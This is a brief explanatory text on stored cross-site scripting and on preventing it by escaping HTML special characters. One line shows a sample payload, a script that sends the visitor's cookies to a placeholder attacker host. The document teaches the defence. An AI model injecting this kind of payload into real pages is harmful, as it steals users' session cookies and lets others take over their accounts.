Cross-site Scripting (XSS) is the type of attacks where malicious scripts are sent to servers as user inputs, then later received and ran automatically by clients.

For example, a server can receive user inputs and later render an HTML that has:

```html
<div>{{ user_input }}</div>
```

An attacker inputs `<script>fetch("http://www.attacker.com?cookie=" + encodeURIComponent(document.cookie))</script>` and submits to the server. When other users request the page, the malicious script runs automatically and sends the user cookies to the attacker.

To prevent this, user inputs should be escaped before rendering HTML. HTML element contents should escape:

- `&` as `&amp;`
- `<` as `&lt;`
- `>` as `&gt;`

And HTML element attributes should escape:

- `"` as `&quot;`
- `'` as `&#x27;`

Web frameworks usually have a Template Engine, which automatically escape special characters before including them into HTML.